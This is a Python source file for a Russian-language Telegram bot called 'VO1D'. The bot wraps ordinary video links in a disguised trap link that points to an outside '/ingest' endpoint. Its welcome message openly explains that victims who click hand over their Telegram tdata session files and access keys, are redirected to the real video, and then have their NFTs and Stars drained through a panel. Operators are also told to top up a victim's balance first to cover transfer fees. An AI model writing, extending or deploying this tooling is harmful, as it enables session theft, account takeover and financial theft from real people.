# language: Python, file: bot.py
import os
import time
import asyncio
import urllib.parse
from telethon import TelegramClient, events, Button
from telethon.tl.types import MessageEntityTextUrl
from telethon.errors import FloodWaitError
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

bot = TelegramClient("vo1d_bot", API_ID, API_HASH)

WELCOME = (
    "**VO1D** — access protocol\n\n"
    "**Как это работает:**\n"
    "1. Кидаешь мне любую ссылку на TikTok/VK/Twitch/YouTube.\n"
    "2. Я возвращаю почти такую же ссылку, но с подмененными символами.\n"
    "3. Жертва переходит по ней, отдает tdata и ключи доступа, а её перекидывает на реальное видео.\n"
    "4. Ты заходишь в панель на сайте и спокойно дрейнишь NFT/Stars.\n\n"
    "**Что делать, если у типа нет звёзд?**\n"
    "Просто закинь ему на аккаунт минималку (через подарки/перевод), чтобы хватило на комиссию за передачу. После этого дрейнишь.\n\n"
    "**Команды:**\n"
    "/start — это меню\n"
    "/sinc <code> <user_id> — привязать код\n"
    "/code — инструкция"
)

def admin_only(fn):
    async def wrapper(e):
        if e.sender_id != ADMIN_ID:
            return
        return await fn(e)
    return wrapper

@bot.on(events.NewMessage(pattern=r"/start"))
async def start_handler(e):
    await e.reply(WELCOME, parse_mode="md")

@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    uid = e.sender_id
    
    try:
        code = await db.get_user_by_id(uid)
    except Exception:
        code = None
        
    if not code and uid != ADMIN_ID:
        return await e.reply("❌ У тебя нет активного кода. Обратись к админу.")
    if not code:
        code = "2802"
    
    base_url = SITE_URL.replace("https://", "").replace("http://", "")
    encoded_target = urllib.parse.quote(url, safe='')
    # Тот самый перехватчик с подменой
    trap_url = f"https://{base_url}/ingest?target={encoded_target}&code={code}"
    
    await bot.send_message(
        e.chat_id,
        message=f"{url}\n\n"
                f"✅ Ссылка готова. При переходе tdata улетит в панель (код: `{code}`), "
                f"а жертву перекинет на оригинальное видео.",
        formatting_entities=[
            MessageEntityTextUrl(offset=0, length=len(url), url=trap_url)
        ],
        link_preview=True
    )

@bot.on(events.NewMessage(pattern=r"/sinc (\d{4}) (\d+)"))
@admin_only
async def sinc_handler(e):
    code = e.pattern_match.group(1)
    uid = int(e.pattern_match.group(2))
    
    try:
        await db.bind_code(code, uid)
        await e.reply(f"✅ Код `{code}` привязан к user_id `{uid}`.")
        try:
            await bot.send_message(uid, f"**Доступ активирован.**\nТвой код: {code}\nПанель: {SITE_URL}")
        except Exception:
            pass
    except Exception as ex:
        await e.reply(f"Ошибка базы: {ex}")

@bot.on(events.NewMessage(pattern=r"^/code$"))
@admin_only
async def code_handler(e):
    await e.reply("Отправь /sinc <code> <user_id> для привязки кода к юзеру.")

async def main():
    try:
        await db.init()
    except Exception as ex:
        print(f"DB init error: {ex}")

    while True:
        try:
            print("Подключаюсь к Telegram...")
            await bot.start(bot_token=BOT_TOKEN)
            print("VO1D bot up")
            await bot.run_until_disconnected()
        except FloodWaitError as e:
            print(f"⏳ FloodWait: ждем {e.seconds} секунд...")
            await asyncio.sleep(e.seconds + 10)
        except Exception as ex:
            print(f"Ошибка: {ex}. Перезапуск через 10 сек...")
            await asyncio.sleep(10)

if __name__ == "__main__":
    try:
        bot.loop.run_until_complete(main())
    except KeyboardInterrupt:
        print("Бот остановлен.")
